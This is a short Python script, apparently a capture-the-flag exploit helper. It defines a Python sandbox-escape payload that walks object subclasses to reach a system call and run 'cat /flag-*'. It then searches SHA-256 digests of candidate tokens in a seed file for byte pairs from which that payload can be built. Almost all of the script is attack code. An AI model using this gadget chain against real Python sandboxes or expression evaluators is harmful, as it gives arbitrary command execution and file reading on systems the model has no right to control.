from hashlib import sha256
PAY="().__class__.__base__.__subclasses__()[159].__init__.__globals__['system']('cat /flag-*')"
# parse candidates and map pair
m={}
for line in open('seed00.out'):
    k,pos,aux,tok=line.split()
    if k!='3':continue
    d=sha256(repr(tok).encode()).digest(); pos=int(pos)
    assert d[pos] in b'\r\n' and d[pos+3]==35
    p=d[pos+1:pos+3]
    m.setdefault(p,[]).append((tok,d,pos))
for i in range(0,len(PAY)-1,2):
 p=PAY[i:i+2].encode()
 print(i,PAY[i:i+2],len(m.get(p,[])),m.get(p,[('MISSING',)])[0][0])
print('len',len(PAY),'unique map',len(m))
